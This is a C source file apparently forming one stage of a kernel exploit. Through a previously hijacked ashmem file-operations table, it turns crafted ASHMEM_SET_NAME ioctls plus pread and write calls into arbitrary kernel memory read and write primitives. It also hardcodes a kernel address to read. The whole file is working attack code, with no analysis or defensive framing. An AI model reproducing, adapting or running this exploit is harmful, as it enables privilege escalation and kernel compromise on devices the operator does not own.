/*
 * krwtool - one-shot kernel write via the hijacked ashmem fops
 * (configfs_buffer overlay: page = target, ioctl SET_NAME writes the blob)
 * usage: krwtool <addr-hex> <val-hex>
 */
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mman.h>

typedef uint32_t u32;
typedef uint8_t u8;

#define ASHMEM_SET_NAME 0x41007701u
#define ASHMEM_MISC_FOPS 0xc1012f54u

static int g_fd = -1;
static u8 g_img[0x40];

static void img_set(u32 page)
{
    memset(g_img, 0, sizeof(g_img));
    *(u32 *)(g_img + 0x10) = page;
    *(u32 *)(g_img + 0x18) = 1;
}

static void blob_commit(void)
{
    char name[256];
    int i, j;
    memset(name, 0x41, sizeof(name));
    for (i = 0; i < 0x35; i++)
        name[i] = g_img[0x0b + i] ? (char)g_img[0x0b + i] : 1;
    name[0x35] = 0;
    ioctl(g_fd, ASHMEM_SET_NAME, name);
    for (i = 0x35; i >= 1; i--) {
        if (g_img[0x0b + i - 1] == 0) {
            memset(name, 0x41, sizeof(name));
            for (j = 0; j < i - 1; j++)
                name[j] = g_img[0x0b + j] ? (char)g_img[0x0b + j] : 1;
            name[i - 1] = 0;
            ioctl(g_fd, ASHMEM_SET_NAME, name);
        }
    }
}

static int krw_read(u32 addr, void *buf, u32 len)
{
    u8 *o = (u8 *)buf;
    u32 done = 0;
    while (done < len) {
        u32 chunk = len - done;
        if (chunk > 0xff) chunk = 0xff;
        img_set(addr + done);
        blob_commit();
        errno = 0;
        ssize_t n = pread(g_fd, o + done, chunk, 0);
        if (n <= 0) {
            fprintf(stderr, "pread fail addr=%08x n=%zd errno=%d\n", addr + done, n, errno);
            return -1;
        }
        done += (u32)n;
    }
    return 0;
}

static int krw_write(u32 addr, const void *buf, u32 len)
{
    u8 *p;
    ssize_t r;
    int e;
    if (len == 0 || len >= 0x1000) return -1;
    p = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) return -1;
    if (mprotect(p + 0x1000, 0x1000, PROT_NONE) != 0) { munmap(p, 0x2000); return -1; }
    memcpy(p + 0x1000 - len, buf, len);
    img_set(addr);
    blob_commit();
    errno = 0;
    r = write(g_fd, p + 0x1000 - len, len + 1);
    e = errno;
    munmap(p, 0x2000);
    return (r < 0 && e == EFAULT) ? 0 : -1;
}

int main(int argc, char **argv)
{
    u32 addr, val, cur = 0, back = 0;
    if (argc < 3) { printf("usage: %s <addr-hex> <val-hex>\n", argv[0]); return 1; }
    addr = (u32)strtoul(argv[1], NULL, 16);
    val = (u32)strtoul(argv[2], NULL, 16);
    g_fd = open("/dev/ashmem", O_RDWR);
    if (g_fd < 0) { perror("open ashmem"); return 2; }
    if (krw_read(ASHMEM_MISC_FOPS, &cur, 4) != 0) { printf("read fops fail\n"); return 3; }
    printf("ashmem_misc.fops before = %08x\n", cur);
    if (krw_write(addr, &val, 4) != 0) { printf("write fail\n"); return 4; }
    if (krw_read(addr, &back, 4) != 0) { printf("readback fail\n"); return 5; }
    printf("after: [%08x] = %08x (want %08x)\n", addr, back, val);
    close(g_fd);
    return back == val ? 0 : 6;
}
